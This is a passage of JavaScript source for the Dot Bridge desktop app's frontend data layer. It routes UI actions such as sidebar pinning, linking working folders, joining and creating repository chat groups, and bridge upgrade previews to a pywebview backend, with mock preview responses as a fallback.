        reminder_mode: mockState.reminder_mode,
        handoff_targets: mockDrawerTargets(),
        languages: mockState.languages
      }));
    },

    clientTheme: function () {
      if (isPywebviewPresent()) {
        return callApi("client_theme", []);
      }
      return Promise.resolve(mockState.theme);
    },

    setTheme: function (id) {
      var next = VALID_THEMES.indexOf(id) !== -1 ? id : SETTING_DEFAULTS.theme;
      if (isPywebviewPresent()) {
        return callApi("set_theme", [next]);
      }
      mockState.theme = next;
      writeStorage(THEME_KEY, next);
      return Promise.resolve({ ok: true });
    },

    // The sidebar's pin. On: it stays out, above other windows. Off: docked, it tucks itself away at the edge once
    // the pointer has left it.
    drawerPinned: function () {
      if (isPywebviewPresent()) {
        return callApi("client_drawer_pinned", []);
      }
      return Promise.resolve({ ok: true, pinned: mockState.drawer_pinned });
    },

    // What keeps a docked sidebar out while the pointer is away, all of it (reasons) for the page loaded at
    // generation, in its report number sequence. Sent at once when the bridge is up: the native dialog it may
    // announce stops the page right after.
    drawerHold: function (reasons, generation, sequence) {
      var api = pywebviewReady && window.pywebview && window.pywebview.api;
      if (api && typeof api.client_drawer_hold === "function") {
        try {
          return Promise.resolve(api.client_drawer_hold(reasons, generation, sequence)).catch(function () { return { ok: false }; });
        } catch (_err) {
          return Promise.resolve({ ok: false });
        }
      }
      if (isPywebviewPresent()) {
        return callApi("client_drawer_hold", [reasons, generation, sequence]);
      }
      return Promise.resolve({ ok: true, current: true });
    },

    setDrawerPinned: function (pinned) {
      if (isPywebviewPresent()) {
        return callApi("set_drawer_pinned", [pinned]);
      }
      mockState.drawer_pinned = pinned;
      return Promise.resolve({ ok: true, pinned: pinned });
    },

    // The sidebar's window buttons: minimize only the sidebar; close it. Closing puts both windows away in the tray
    // or quits Dot Bridge ("tray", "quit"), whichever was chosen; the answer is "ask" until something is. A choice
    // given here is kept. A preview page only collapses.
    minimizeDrawer: function () {
      if (isPywebviewPresent()) {
        return callApi("client_drawer_minimize", []);
      }
      return Promise.resolve({ ok: true, minimizing: false });
    },

    closeDrawer: function (action) {
      if (isPywebviewPresent()) {
        return pywebviewReady ? callApi("client_drawer_close", action ? [action] : []) : closeWindow();
      }
      if (action) this.setCloseAction(action);
      if (!mockState.close_action) return Promise.resolve({ ok: true, action: "ask" });
      mockState.drawer_open = false;
      return Promise.resolve({ ok: true, action: mockState.close_action });
    },

    // Whether a choice made in the page can reach the backend (a preview page keeps its own).
    canClose: function () {
      return pywebviewReady || !isPywebviewPresent();
    },

    setCloseAction: function (action) {
      if (isPywebviewPresent()) {
        return callApi("set_close_action", [action]);
      }
      mockState.close_action = action;
      writeStorage(CLOSE_KEY, action);
      return Promise.resolve({ ok: true });
    },

    // The chat card's minimize button: only the card goes to the taskbar or the Dock. A preview page has no
    // window to minimize.
    minimizeChat: function () {
      if (isPywebviewPresent()) {
        return callApi("client_chat_minimize", []);
      }
      return Promise.resolve({ ok: true, minimizing: false });
    },

    setAutoPopup: function (group, on) {
      var flag = on === true;
      if (isPywebviewPresent()) {
        return callApi("client_set_auto_popup", [group, flag]);
      }
      var groupObj = typeof group === "string" && group ? findMockGroup(group) : null;
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText(group ? "preview.group_missing" : "preview.invalid_args") });
      }
      groupObj.auto_popup = flag;
      return Promise.resolve({ ok: true, group: groupObj.group, auto_popup: flag });
    },

    setReminderMode: function (mode, group) {
      var hasGroup = typeof group === "string" && Boolean(group);
      var allowed = hasGroup ? VALID_REMINDER_MODES.concat(["follow"]) : VALID_REMINDER_MODES;
      if (allowed.indexOf(mode) === -1) {
        return Promise.resolve({ ok: false, error: previewText("preview.alert_mode_invalid") });
      }
      if (isPywebviewPresent()) {
        return callApi("set_reminder_mode", hasGroup ? [mode, group] : [mode]);
      }
      if (hasGroup) {
        var groupObj = findMockGroup(group);
        if (!groupObj) {
          return Promise.resolve({ ok: false, error: previewText("preview.group_missing") });
        }
        if (mode === "follow") {
          groupObj.reminder_follow = true;
          groupObj.reminder_mode = mockState.reminder_mode;
          return Promise.resolve({
            ok: true,
            reminder_mode: mockState.reminder_mode,
            group: groupObj.group,
            follow: true
          });
        }
        groupObj.reminder_follow = false;
        groupObj.reminder_mode = mode;
        return Promise.resolve({
          ok: true,
          reminder_mode: mode,
          group: groupObj.group,
          follow: false
        });
      }
      mockState.reminder_mode = mode;
      writeStorage(REMINDER_KEY, mode);
      syncMockCounts();
      return Promise.resolve({ ok: true, reminder_mode: mode, group: null, follow: false });
    },

    // Empty: the name given on this device goes, and the group goes by its own name again (GROUP.md's, else the
    // repository's), as groupadmin.set_group_label.
    setGroupLabel: function (group, label) {
      var cleanLabel = typeof label === "string" ? label.trim() : "";
      if (isPywebviewPresent()) {
        return callApi("set_group_label", [group, cleanLabel]);
      }
      var groupObj = group ? findMockGroup(group) : null;
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_missing") });
      }
      if (cleanLabel) {
        groupObj.renamed = true;
      } else {
        delete groupObj.renamed;
        cleanLabel = groupObj.group_name || groupObj.group.split("/").pop();
      }
      groupObj.label = cleanLabel;
      (mockState.starred || []).forEach(function (s) {
        if (s && s.group === groupObj.group) s.label = cleanLabel;
      });
      (mockState.warnings || []).forEach(function (w) {
        if (w && w.group === groupObj.group) w.label = cleanLabel;
      });
      return Promise.resolve({ ok: true, group: groupObj.group, label: cleanLabel });
    },

    // A group's working folder (the sidebar's working folder card). The preview takes any path mockWorkdirRefusal
    // does not refuse, except, with the reminder ticked, one with "tracked" (Git tracks its
    // .claude/settings.local.json). sessionHooks: the card's tick;
    // omitted, the folder linked now keeps what it has and another one gets the reminder (Claude is the sample
    // analysis backend). runningHooks: the tick of the hooks for running sessions (the handoff dialog's, the
    // card's second one): true turns the reminder on as well, false takes only them out.
    linkWorkdir: function (group, folder, confirmed, sessionHooks, runningHooks, legacyHooks) {
      if (confirmed !== undefined && confirmed !== true) return Promise.resolve({ok: false, code: "confirm_required"});
      if (isPywebviewPresent()) {
        if (legacyHooks === true) {
          return callApi("client_link_workdir", [group, folder, true, sessionHooks, runningHooks, true]);
        }
        if (typeof runningHooks === "boolean") {
          return callApi("client_link_workdir", [group, folder, true,
            typeof sessionHooks === "boolean" ? sessionHooks : null, runningHooks]);
        }
        return callApi("client_link_workdir", typeof sessionHooks === "boolean" ? [group, folder, true, sessionHooks]
          : [group, folder]);
      }
      var groupObj = findMockGroup(group);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_missing") });
      }
      var path = typeof folder === "string" ? folder.trim() : "";
      var refusal = mockWorkdirRefusal(path, groupObj.group);
      if (refusal) return Promise.resolve(refusal);
      var same = groupObj.workdir === path;
      var hooks = runningHooks === true ? true : typeof sessionHooks === "boolean" ? sessionHooks
        : (same ? groupObj.session_hooks !== false : true);
      if (hooks && /tracked/i.test(path)) {
        return Promise.resolve({ ok: false, code: "workdir_tracked", error: previewText("preview.workdir_tracked") });
      }
      var running = hooks && (typeof runningHooks === "boolean" ? runningHooks : same && groupObj.running_hooks === true);
      groupObj.workdir = path;
      groupObj.session_hooks = hooks;
      groupObj.running_hooks = running;
      return Promise.resolve({ ok: true, code: "linked", project_folder: mockProjectFolder(groupObj), group: groupObj.group,
        workdir: path, session_hooks: hooks, running_hooks: running });
    },

    unlinkWorkdir: function (group) {
      if (isPywebviewPresent()) return callApi("client_unlink_workdir", [group]);
      var groupObj = findMockGroup(group);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_missing") });
      }
      groupObj.workdir = null;
      groupObj.running_hooks = false;
      return Promise.resolve({ ok: true, group: groupObj.group, workdir: null });
    },

    // The system's folder picker; in the preview it always picks the same sample folder.
    chooseWorkdir: function (start) {
      if (isPywebviewPresent()) return callApi("client_choose_workdir", [typeof start === "string" && start ? start : null]);
      return Promise.resolve({ path: "D:\\Projects\\trail-map" });
    },

    // Folders on this device that look like clones of the group's repository (the working folder card lists
    // them). The preview has some for three groups, never the folder linked now.
    workdirCandidates: function (group) {
      if (isPywebviewPresent()) return callApi("client_workdir_candidates", [group]);
      var groupObj = findMockGroup(group);
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.group_missing") });
      }
      var found = (MOCK_WORKDIR_CANDIDATES[groupObj.group] || []).filter(function (row) {
        return row.path !== groupObj.workdir;
      });
      return Promise.resolve({ ok: true, group: groupObj.group, candidates: found.map(function (row) {
        return { path: row.path, source: row.source };
      }), session_hooks: groupObj.session_hooks !== false,
        running_hooks: Boolean(groupObj.workdir && groupObj.running_hooks === true) });
    },

    writeRequest: function (key, preview, confirmed) {
      if (isPywebviewPresent()) return callApi("client_write_request", [key, preview, confirmed]);
      if (confirmed) {
        // A failure the backend cannot explain: the general sentence, marked by its code.
        if (key.includes("error")) {
          return Promise.resolve({ok: false, sent: false, error: previewText("preview.join_failed"), code: "join_failed"});
        }
        return Promise.resolve({ok: true, sent: true});
      }
      return Promise.resolve({ok: true, preview: {key: key, login: mockState.me,
        body: "sage-join-request v1\n" + key + "\n我已安装 Dot Bridge，请求写权限"}});  // i18n: preview (the request as posted)
    },

    // The groups found on this device that are not added (drawer_data.discovered has the same); refresh: looks in the
    // folders of this device first.
    discovered: function (refresh) {
      if (isPywebviewPresent()) return callApi("client_discovered", [refresh === true]);
      return Promise.resolve(Object.assign({ ok: true }, mockDiscovered()));
    },

    discoveryIgnore: function (key, on) {
      if (isPywebviewPresent()) return callApi("client_discovery_ignore", [key, on === true]);
      mockState.discovery_ignored = (mockState.discovery_ignored || []).filter(function (k) { return k !== key; });
      if (on) mockState.discovery_ignored.push(key);
      return Promise.resolve({ ok: true, item: key, ignored: on === true });
    },

    // group: another group of the repository (its folder in .bridge/groups/); without it, a repository with more
    // than its default group answers with the list of them (code "groups").
    addGroupCheck: function (link, branch, cloneDir, group) {
      if (isPywebviewPresent()) {
        var asked = [link, branch || null, cloneDir || null].concat(group ? [group] : []);
        return callApi("client_add_group_check", asked).then(function (res) {
          // Older bridges supply only the stable join_status wire value.
          if (!res || res.code) return res;
          var codes = { "将加入": "ready", "只读加入": "readonly", "已添加": "already_added", no_bridge: "no_bridge" };  // i18n: wire
          return Object.assign({code: codes[res.status] || "join_failed"}, res);
        });
      }
      var slug = parseMockRepoLink(link);
      if (!slug) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.repo_link_invalid") });
      }
      if (group && cloneDir && /reuse|existing|worktree/i.test(cloneDir)) {
        return Promise.resolve({ ok: false, code: "subgroup_own_clone", error: previewText("preview.subgroup_own_clone") });
      }
      if (group) {
        var groupKey = slug + "/" + group;
        if (findMockGroupCasefold(groupKey)) {
          return Promise.resolve({ok: true, key: groupKey, group: group, code: "already_added", status: "已添加",  // i18n: wire
            project_folder: mockProjectFolder(findMockGroupCasefold(groupKey))});
        }
        return Promise.resolve({ok: true, key: groupKey, group: group, status: "将加入", reason: "",  // i18n: wire
          code: "ready", path: "/demo/moonfen/groups/mock-new/repo", workdir: null, exposure: mockExposure(slug),
          one_click: mockExposure(slug) === "private", me: mockState.me, branch: branch || "develop", scope: "bridge"});
      }
      if (/multi/i.test(slug)) {
        // A repository with another group beside its default one: its rows, GROUP.md as the remote has it.
        var repoName = slug.split("/")[1];
        var rowStatus = function (key) { return findMockGroupCasefold(key) ? "已添加" : "将加入"; };  // i18n: wire
        return Promise.resolve({ok: true, code: "groups", status: "多个群", key: slug, github: slug,  // i18n: wire
          branch: branch || "develop", exposure: mockExposure(slug), can_create: true, groups: [
            {group: null, key: slug, label: repoName, status: rowStatus(slug), reason: "", info: null},
            {group: "chat", key: slug + "/chat", label: repoName + " · chat", status: rowStatus(slug + "/chat"),
             reason: "", info: {name: "Reed lounge", purpose: "闲聊", project: ""}}]});  // i18n: wire
      }
      var existing = findMockGroupCasefold(slug);
      if (existing) {
        return Promise.resolve({
          ok: true,
          key: existing.group, code: "already_added",
          project_folder: mockProjectFolder(existing),
          can_request: existing.readonly_reason === NO_PUSH_REASON,
          status: "已添加",  // i18n: wire
          reason: "",
          path: "/demo/moonfen/groups/existing/repo",
          workdir: existing.workdir || null
        });
      }
      var low = slug.toLowerCase();
      if (low.indexOf("missing") !== -1 || low.indexOf("404") !== -1 || low.indexOf("fail") !== -1) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.repo_unreadable") });
      }
      if (low.indexOf("nobridge") !== -1 || low.indexOf("new") !== -1 || low.indexOf("empty") !== -1) {
        return Promise.resolve({ok: false, status: "no_bridge", code: "no_bridge", branch: branch || "develop",
          path: cloneDir || "/demo/moonfen/groups/mock-new/repo", reuse: false, can_create: !low.includes("readonly"),
          exposure: mockExposure(slug), workdir_candidates: mockCheckCandidates(slug, cloneDir)});
      }
      if (low.indexOf("nomember") !== -1 || low.indexOf("denied") !== -1) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.ask_member_to_add") });
      }
      if (low.indexOf("readonly") !== -1 || low.indexOf("-ro") !== -1 || low.indexOf("/ro") !== -1) {
        return Promise.resolve({
          ok: true,
          key: slug,
          status: "只读加入",  // i18n: wire
          reason: NO_PUSH_REASON,
          code: "readonly", path: cloneDir || "/demo/moonfen/groups/mock-ro/repo",
          workdir: null, exposure: mockExposure(slug),
          workdir_candidates: mockCheckCandidates(slug, cloneDir),
          me: mockState.me,
          branch: branch || "develop",
          scope: "bridge"
        });
      }
      return Promise.resolve({
        ok: true,
        key: slug,
        status: "将加入",  // i18n: wire
        reason: "",
        code: "ready", path: cloneDir || "/demo/moonfen/groups/mock-new/repo",
        workdir: null, exposure: mockExposure(slug), one_click: mockExposure(slug) === "private",
        workdir_candidates: mockCheckCandidates(slug, cloneDir),
        me: mockState.me,
        branch: branch || "develop",
        scope: "bridge"
      });
    },

    addGroup: function (link, workdir, confirm, branch, status, cloneDir, group) {
      var cleanWorkdir = (typeof workdir === "string" && workdir.trim()) ? workdir.trim() : null;
      var flag = confirm === true;
      if (isPywebviewPresent()) {
        return callApi("client_add_group", [link, cleanWorkdir, flag, branch, status, cloneDir || null]
          .concat(group ? [group] : []));
      }
      if (group && cloneDir && /reuse|existing|worktree/i.test(cloneDir)) {
        return Promise.resolve({ ok: false, code: "subgroup_own_clone", error: previewText("preview.subgroup_own_clone") });
      }
      if (!flag) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.join_needs_confirm") });
      }
      return DotBridgeData.addGroupCheck(link, branch, cloneDir, group).then(function (check) {
        if (check && check.code === "no_bridge") {
          // Joining goes past the check: the backend refuses with its own sentence and code.
          return { ok: false, error: previewText("preview.no_bridge_join"), code: "create_bridge" };
        }
        if (!check || check.ok === false) {
          return check || { ok: false, code: "join_failed", error: previewText("preview.repo_check_failed") };
        }
        if (check.code === "already_added") {  // i18n: wire
          return check;
        }
        var refusal = cleanWorkdir ? mockWorkdirRefusal(cleanWorkdir, check.key) : null;
        if (refusal) return refusal;
        var isReadonly = check.code === "readonly";  // i18n: wire
        var key = check.key;
        var label = check.group ? key.split("/")[1] + " · " + check.group : (key.split("/")[1] || key);
        var nowIso = new Date().toISOString();
        mockState.groups.unshift({
          group: key,
          workdir: cleanWorkdir,
          label: label,
          me: mockState.me,
          unread: 0,
          new: 0,
          pending: 0,
          scanned_at: Math.floor(Date.now() / 1000),
          not_scanned: false,
          last_activity: nowIso,
          scope: "bridge",
          exposure: check.exposure || "private",
          reminder_mode: mockState.reminder_mode,
          reminder_follow: true,
          auto_popup: false,
          readonly: isReadonly,
          readonly_reason: isReadonly ? (check.reason || NO_PUSH_REASON) : null,
          error: null,
          members: [mockState.me, "reedfox"],
          platforms: { mistfin: "Windows", reedfox: "Mac" }
        });
        mockState.messagesByGroup[key] = [];
        syncMockCounts();
        return {
          ok: true,
          key: key,
          can_request: isReadonly, code: isReadonly ? "readonly" : "joined",
          status: isReadonly ? "只读加入" : "已加入",  // i18n: wire
          reason: check.reason || "",
          path: check.path,
          project_folder: mockProjectFolder(findMockGroup(key)),
          workdir: cleanWorkdir
        };
      });
    },

    // groupInfo: {name, purpose, project} of the new group's GROUP.md; a field left null takes the backend's default
    // (the repository's name, 开发).
    createBridgePreview: function (link, platform, agentsLine, branch, workdir, cloneDir, groupInfo) {
      var plat = (typeof platform === "string" && platform.trim()) ? platform.trim() : "Windows";
      var withAgents = Boolean(agentsLine);
      if (isPywebviewPresent()) {
        return callApi("client_create_bridge_preview", [link, plat, withAgents, branch, workdir, cloneDir || null,
                                                        groupInfo || null]);
      }
      var slug = parseMockRepoLink(link);
      if (!slug) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.repo_link_invalid") });
      }
      if (findMockGroupCasefold(slug)) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.group_already_added") });
      }
      if (/readonly|nopush/i.test(slug)) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.no_push_access") });
      }
      var refusal = workdir ? mockWorkdirRefusal(workdir, slug) : null;
      if (refusal) return Promise.resolve(refusal);
      var me = mockState.me || "mistfin";
      /* i18n-exempt-begin: preview user content (the bridge files written to the repository) */
      var files = {
        ".bridge/PROTOCOL.md": "# 月沼观测站（演示）\n\n只读 Dot Bridge 已审的观测记录。请在 Dot Bridge 中预览回复，用户确认后再发送。\n",
        ".bridge/TEMPLATE.md": "---\nfrom: mistfin\nto: reedfox\nmention: 是\ntype: 提问\nreply_to:\n---\n## 一句话摘要\n请核对北岸水位。\n\n## 问题\n水尺读数是多少？\n\n## 已读确认\n- [ ] reedfox\n",
        ".bridge/contracts.md": buildMockContracts([me], (function () { var p = {}; p[me] = plat; return p; })()),
        ".bridge/README.md": "# 群聊桥\n\n本目录由 Dot Bridge 自动初始化，具体规则见 `.bridge/PROTOCOL.md`。\n",
        ".bridge/VERSION": "1\n",
        ".bridge/inbox/.gitkeep": "",
        ".bridge/archive/.gitkeep": "",
        ".bridge/status/.gitkeep": ""
      };
      if (withAgents) {
        files["AGENTS.md"] = "# 项目协作指南\n\n记录水位时请注明观测点和单位。\n\n本仓库的 AI 群聊见 .bridge/PROTOCOL.md，按其中规则办。\n";
      }
      var about = {
        name: (groupInfo && typeof groupInfo.name === "string" && groupInfo.name.trim()) || slug.split("/").pop(),
        purpose: (groupInfo && groupInfo.purpose) || "开发",
        project: (groupInfo && typeof groupInfo.project === "string") ? groupInfo.project.trim() : ""
      };
      files[".bridge/GROUP.md"] = "---\nname: " + about.name + "\npurpose: " + about.purpose + "\n" +
        (about.project ? "project: " + about.project + "\n" : "") + "---\n";
      /* i18n-exempt-end */
      var previewHash = mockHexHash("bridge:" + slug + ":" + plat + ":" + String(withAgents) + ":" + cloneDir + ":" + workdir +
        ":" + files[".bridge/GROUP.md"]);
      var receipt = {
        key: slug,
        branch: branch || "develop",
        base: "392ee7107af997bd074715564c16d01296f29eae",
        me: me,
        platform: plat,
        agents_line: withAgents,
        exposure: mockExposure(slug), public_ack: mockExposure(slug) === "public",
        clone_dir: cloneDir || "/demo/moonfen/groups/mock-new/repo", reuse: false, code: "ready",
        workdir: workdir || null,
        group_info: about,
        files: files,
        preview_hash: previewHash
      };
      mockState.bridgePreviews[slug.toLowerCase()] = clone(receipt);
      return Promise.resolve(Object.assign({ ok: true }, clone(receipt)));
    },

    createBridgeConfirm: function (link, previewHash, confirm, workdir, publicOk) {
      var cleanWorkdir = (typeof workdir === "string" && workdir.trim()) ? workdir.trim() : null;
      var flag = confirm === true;
      if (isPywebviewPresent()) {
        return callApi("client_create_bridge_confirm", [link, previewHash, flag, cleanWorkdir, publicOk === true]);
      }
      if (!flag || typeof previewHash !== "string" || !previewHash) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.bridge_confirm_first") });
      }
      var slug = parseMockRepoLink(link);
      if (!slug) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.group_link_invalid") });
      }
      var saved = mockState.bridgePreviews[slug.toLowerCase()];
      if (!saved || saved.preview_hash !== previewHash) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.preview_hash_mismatch") });
      }
      var refusal = cleanWorkdir ? mockWorkdirRefusal(cleanWorkdir, slug) : null;
      if (refusal) return Promise.resolve(refusal);
      if (/pushfail/i.test(slug)) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.push_rejected") });
      }
      var key = saved.key;
      // The creator's own GROUP.md is reviewed already: the group goes by its name at once.
      var label = (saved.group_info && saved.group_info.name) || key.split("/")[1] || key;
      var nowIso = new Date().toISOString();
      var platforms = {};
      platforms[saved.me] = saved.platform || "Windows";
      mockState.groups.unshift({
        group: key,
        workdir: cleanWorkdir || saved.workdir,
        label: label,
        group_name: label,
        info: saved.group_info ? clone(saved.group_info) : null,
        me: saved.me,
        unread: 0,
        new: 0,
        pending: 0,
        scanned_at: Math.floor(Date.now() / 1000),
        not_scanned: false,
        last_activity: nowIso,
        scope: "bridge",
        reminder_mode: mockState.reminder_mode,
        reminder_follow: true,
        auto_popup: false,
        readonly: false,
        readonly_reason: null,
        error: null,
        members: [saved.me],
        platforms: platforms
      });
      mockState.messagesByGroup[key] = [];
      delete mockState.bridgePreviews[slug.toLowerCase()];
      syncMockCounts();
      return Promise.resolve({
        ok: true,
        key: key,
        label: label,
        code: "created", path: saved.clone_dir, reuse: saved.reuse, status: "已建桥",  // i18n: wire
        project_folder: mockProjectFolder(findMockGroup(key)),
        sha: "53fd53bd14c31afdd7aa5f605bdc9f22c7ea669e"
      });
    },

    // A new group in the repository link, in .bridge/groups/<group> (backend bridgeadmin.create_subgroup).
    createSubgroupPreview: function (link, group, platform, branch, workdir, cloneDir, groupInfo) {
      var plat = (typeof platform === "string" && platform.trim()) ? platform.trim() : "Windows";
      if (isPywebviewPresent()) {
        return callApi("client_create_subgroup_preview", [link, group, plat, branch || null, workdir || null,
                                                          cloneDir || null, groupInfo || null]);
      }
      var slug = parseMockRepoLink(link);
      if (!slug) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.repo_link_invalid") });
      }
      if (cloneDir && /reuse|existing|worktree/i.test(cloneDir)) {
        return Promise.resolve({ ok: false, code: "subgroup_own_clone", error: previewText("preview.subgroup_own_clone") });
      }
      var key = slug + "/" + group;
      if (findMockGroupCasefold(key)) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.group_already_added") });
      }
      var refusal = workdir ? mockWorkdirRefusal(workdir, key) : null;
      if (refusal) return Promise.resolve(refusal);
      var root = ".bridge/groups/" + group + "/";
      var me = mockState.me || "mistfin";
      var about = {
        name: (groupInfo && typeof groupInfo.name === "string" && groupInfo.name.trim()) || group,
        purpose: (groupInfo && groupInfo.purpose) || "开发",  // i18n: wire
        project: (groupInfo && typeof groupInfo.project === "string") ? groupInfo.project.trim() : ""
      };
      var files = {};
      ["PROTOCOL.md", "TEMPLATE.md", "README.md"].forEach(function (name) { files[root + name] = "# " + name + "\n"; });
      files[root + "contracts.md"] = buildMockContracts([me], (function () { var p = {}; p[me] = plat; return p; })());
      files[root + "VERSION"] = "1\n";
      ["inbox/.gitkeep", "archive/.gitkeep", "status/.gitkeep"].forEach(function (name) { files[root + name] = ""; });
      files[root + "GROUP.md"] = "---\nname: " + about.name + "\npurpose: " + about.purpose + "\n" +
        (about.project ? "project: " + about.project + "\n" : "") + "---\n";
      var receipt = {
        key: key, group: group, branch: branch || "develop", base: "392ee7107af997bd074715564c16d01296f29eae",
        me: me, platform: plat, exposure: mockExposure(slug), public_ack: mockExposure(slug) === "public",
        clone_dir: cloneDir || "/demo/moonfen/groups/mock-new/repo", reuse: false, code: "ready", workdir: workdir || null,
        group_info: about, files: files,
        preview_hash: mockHexHash("subgroup:" + key + ":" + plat + ":" + workdir + ":" + files[root + "GROUP.md"])
      };
      mockState.bridgePreviews[key.toLowerCase()] = clone(receipt);
      return Promise.resolve(Object.assign({ ok: true }, clone(receipt)));
    },

    createSubgroupConfirm: function (link, group, previewHash, confirm, workdir, publicOk) {
      var cleanWorkdir = (typeof workdir === "string" && workdir.trim()) ? workdir.trim() : null;
      var flag = confirm === true;
      if (isPywebviewPresent()) {
        return callApi("client_create_subgroup_confirm", [link, group, previewHash, flag, cleanWorkdir,
                                                          publicOk === true]);
      }
      var slug = parseMockRepoLink(link);
      var saved = slug ? mockState.bridgePreviews[(slug + "/" + group).toLowerCase()] : null;
      if (!flag || !saved || saved.preview_hash !== previewHash) {
        return Promise.resolve({ ok: false, code: "join_failed", error: previewText("preview.preview_hash_mismatch") });
      }
      var label = saved.group_info.name;
      var platforms = {};
      platforms[saved.me] = saved.platform || "Windows";
      mockState.groups.unshift({
        group: saved.key, workdir: cleanWorkdir || saved.workdir, label: label, group_name: label,
        info: clone(saved.group_info), me: saved.me, unread: 0, new: 0, pending: 0,
        scanned_at: Math.floor(Date.now() / 1000), not_scanned: false, last_activity: new Date().toISOString(),
        scope: "bridge", reminder_mode: mockState.reminder_mode, reminder_follow: true, auto_popup: false, readonly: false,
        readonly_reason: null, error: null, members: [saved.me], platforms: platforms
      });
      mockState.messagesByGroup[saved.key] = [];
      delete mockState.bridgePreviews[saved.key.toLowerCase()];
      syncMockCounts();
      return Promise.resolve({
        ok: true, key: saved.key, group: group, label: label, code: "created", status: "已建桥",  // i18n: wire
        path: saved.clone_dir, reuse: false, project_folder: mockProjectFolder(findMockGroup(saved.key)),
        sha: "53fd53bd14c31afdd7aa5f605bdc9f22c7ea669e"
      });
    },

    upgradeBridgeStatus: function (key) {
      if (isPywebviewPresent()) return callApi("client_upgrade_bridge_status", [key]);
      var group = findMockGroup(key);
      if (!group) return Promise.resolve({ ok: false, error: previewText("preview.group_not_added") });
      var mixed = isMixedUpgradePreview();
      var singleOnly = getQueryParam("upgrade_single") === "1";
      var current = Boolean(group.upgraded) ||
        (singleOnly && key !== "moonfen/field-notes") ||
        (mixed && key === "demo/reed-songs");
      var customizedKey = key === "moonfen/trail-map" || key === "moonfen/tide-log" || key === "moonfen/reed-survey";
      var customized = (!current || group.keptCustom) && customizedKey;
      var groupPreset = key === "moonfen/tide-log"
        ? "clean"
        : (key === "moonfen/reed-survey"
          ? "conflict"
          : (mixed && key === "moonfen/trail-map"
            ? "missing"
            : (getQueryParam("upgrade_merge") || "missing")));
      var older = !current && (!customized || ["clean", "conflict"].includes(groupPreset));
      var result = {
        ok: true, key: key, target_version: "2.0", major: older ? 1 : 2,
        minor: customized ? null : (current ? 0 : 1), supported: true,
        classification: older ? "older-major" : (customized ? "customized" : "up-to-date"),
        customized: customized, available: !current, can_upgrade: !current && !group.readonly,
        has_push: !group.readonly, readonly: Boolean(group.readonly),
        // Written once, in the language of this answer, as by the app's backend; the page words reason_code.
        reason: group.readonly ? previewText("preview.upgrade_needs_write") : "",
        reason_code: group.readonly ? "no_push" : ""
      };
      return Promise.resolve(result);
    },

    upgradeBridgePreview: async function (key, choices) {
      if (isPywebviewPresent()) return callApi("client_upgrade_bridge_preview", [key, choices || null]);
      var status = await DotBridgeData.upgradeBridgeStatus(key);
      if (!status.can_upgrade) return { ok: false, error: status.error || status.reason || previewText("preview.upgrade_unavailable") };
      var mixed = isMixedUpgradePreview();
      var preset = key === "moonfen/tide-log"
        ? "clean"
        : (key === "moonfen/reed-survey"
          ? "conflict"
          : (mixed && key === "moonfen/trail-map"
            ? "missing"
            : (getQueryParam("upgrade_merge") || "missing")));
      var merging = status.customized && (preset === "clean" || preset === "conflict");
      var overwrite = status.customized && !merging;
      var groups = { keep: [], add: [], conflict: [] };
      var diffs = {}, files = {};
      choices = choices || {};
      function compare(before, after) {
        return before === after ? "" : "@@ -1 +1 @@\n-" + before + "+" + after;
      }
      function item(kind, name, original, ours, theirs) {
        var path = ".bridge/" + name;
        var id = kind + "-" + (groups[kind].length + 1);
        var choice = kind === "conflict" ? choices[id] || null : null;
        groups[kind].push({
          id: id, path: path, line: 1, original: original, group: ours, template: theirs, choice: choice,
          group_diff: compare(original, ours), template_diff: compare(original, theirs)
        });
        files[path] = kind === "add" || choice === "template" ? theirs : ours;
        diffs[path] = compare(ours, files[path]);
      }
      /* i18n-exempt-begin: preview user content (lines of the group's protocol files) */
      if (merging) {
        if (key === "moonfen/tide-log") {
          item("keep", "PROTOCOL.md", "记录涨落潮时间\n", "记录涨落潮时间与风向\n", "记录涨落潮时间\n");
          item("add", "TEMPLATE.md", "记录进度\n", "记录进度\n", "写明下一步任务\n");
        } else if (key === "moonfen/reed-survey") {
          item("keep", "PROTOCOL.md", "交接时记录日期\n", "交接时记录日期与样点编号\n", "交接时记录日期\n");
          item("conflict", "TEMPLATE.md", "记录进度\n", "写明东岸复测人\n", "写明下一步任务\n");
        } else {
          item("keep", "PROTOCOL.md", "交接时记录日期\n", "交接时记录日期和时区\n", "交接时记录日期\n");
          if (preset === "conflict") {
            item("conflict", "TEMPLATE.md", "记录进度\n", "写明下一班负责人\n", "写明下一步任务\n");
          } else {
            item("add", "TEMPLATE.md", "记录进度\n", "记录进度\n", "写明下一步任务\n");
          }
        }
      } else {
        var before = overwrite ? "本群约定\n" : "旧版交接规则\n";
        item("add", "PROTOCOL.md", before, before, "新版交接规则\n");
        item("add", "TEMPLATE.md", "记录进度\n", "记录进度\n", "写明下一步任务\n");
      }
      /* i18n-exempt-end */
      if (status.major === 1) {
        item("add", "VERSION", "1\n", "1\n", "2\n");
      } else {
        files[".bridge/VERSION"] = "2\n";
        diffs[".bridge/VERSION"] = "";
      }
      if (Object.keys(choices).some(function (id) {
        return !groups.conflict.some(function (c) { return c.id === id; }) ||
          !["group", "template"].includes(choices[id]);
      })) return { ok: false, error: previewText("preview.conflict_choice_invalid") };
      var counts = { keep: groups.keep.length, add: groups.add.length, conflict: groups.conflict.length };
      var result = {
        ok: true, key: key, branch: "main", me: mockState.me, version: status.target_version,
